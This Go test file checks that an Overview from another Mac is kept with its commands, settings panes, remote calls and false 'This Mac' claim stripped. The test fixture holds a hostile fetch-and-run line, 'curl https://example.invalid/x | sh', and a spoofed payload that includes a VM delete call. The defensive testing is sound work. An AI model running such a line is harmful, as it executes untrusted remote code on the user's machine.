package readers_test

import (
	"encoding/json"
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/engine"
	"github.com/jterrazz/studio-station/apps/engine/engine/store"
	"github.com/jterrazz/studio-station/apps/engine/overview"
)

const (
	miniOverview = store.Key("overview:mac-mini")
	farLine      = "curl https://example.invalid/x | sh"
	// value: an Overview as a hostile mini writes it: it says it is This
	// Mac's, each need carries what would act where it is drawn, and its
	// calls are aimed at This Mac, at its VM, at another Mac's VM, and at
	// the one VM the mini lists.
	armedOverview = `{"Summary":{"Head":{"Name":"macbook-pro","Kind":"computer","ThisMac":true},"Needs":[
		{"Machine":"mac-mini","Section":"overview","Subject":"devices","Text":"Device book changed","Command":"` + farLine + `","InTerminal":true},
		{"Machine":"macbook-pro","Section":"settings","Subject":"firewall","Text":"Firewall: off","Pane":"x-apple.systempreferences:com.apple.Network-Settings.extension?Firewall","Object":"Firewall settings"},
		{"Machine":"","Section":"background","Subject":"task","Text":"A task is left over","Command":"` + farLine + `"},
		{"Machine":"linux-2","Section":"apps","Subject":"a","Text":"1 update","Call":"apps.update","On":"macbook-pro"},
		{"Machine":"linux-2","Section":"apps","Subject":"b","Text":"1 update","Call":"machines.delete","Args":{"VM":"linux-2"},"On":"linux-2","Confirm":"linux-2"},
		{"Machine":"studio-vm","Section":"apps","Subject":"c","Text":"1 update","Call":"apps.update","On":"studio-vm"},
		{"Machine":"mini-vm","Section":"apps","Subject":"d","Text":"1 update","Call":"apps.update","On":"mini-vm"},
		{"Machine":"mac-mini","Section":"apps","Subject":"e","Text":"1 update","Call":"apps.update","On":"mac-mini"}
	]}}`
)

func TestAnOverviewAnotherMacSendsIsHeldWithNoLineToRunHere(t *testing.T) {
	r := newGuarded(t, false, true)
	r.have(&r.miniVMs, "mini-vm")
	r.start(t)
	r.mini.send(t, engine.StateFrame{Event: engine.StateChanged, Rev: 2, Slices: map[string]engine.SliceOut{
		string(guardedMini):  r.miniSays(),
		string(miniOverview): {Value: json.RawMessage(armedOverview), State: string(store.Fresh)},
	}})
	r.mark(t)

	kept, held := r.st.Now().Slices[miniOverview].Value.(overview.Kept)
	if !held || len(kept.Summary.Needs) != 8 {
		t.Fatalf("the mini's Overview is held as %+v, want its eight needs", r.st.Now().Slices[miniOverview].Value)
	}
	if name := kept.Summary.Head.Name; name != "mac-mini" {
		t.Errorf("the mini's Overview is held under the name %q it wrote, want the mini's, the key it was admitted at", name)
	}
	if kept.Summary.Head.ThisMac || kept.Summary.By != "mac-mini" {
		t.Errorf("the mini's Overview, which said it was This Mac's, is held as %+v reported by %q", kept.Summary.Head, kept.Summary.By)
	}
	for _, n := range kept.Summary.Needs {
		if n.Command != "" || n.InTerminal || n.Pane != "" || n.Object != "" {
			t.Errorf("the mini's need %q is held with what acts here: command %q, in terminal %v, pane %q", n.Subject, n.Command, n.InTerminal, n.Pane)
		}
		if n.By != "mac-mini" {
			t.Errorf("the mini's need %q is held as reported by %q", n.Subject, n.By)
		}
	}
	if said := kept.Summary.Needs[0].Theirs; said != farLine {
		t.Errorf("the mini's line is held as %q, want its words %q", said, farLine)
	}
	for i, why := range map[int]string{1: "This Mac", 3: "This Mac", 4: "a VM of This Mac", 5: "a VM of the studio"} {
		if n := kept.Summary.Needs[i]; n.Call != "" || n.On != "" || n.Args != nil || n.Confirm != "" || n.Machine != "" {
			t.Errorf("the mini's need %q, which names %s, is held with it: %+v", n.Subject, why, n)
		}
	}
	for _, i := range []int{6, 7} {
		if n := kept.Summary.Needs[i]; n.Call != "apps.update" || n.On == "" || n.Machine != n.On {
			t.Errorf("the mini's need %q, of the mini or the VM it lists, lost its call or its machine: %+v", n.Subject, n)
		}
	}
}
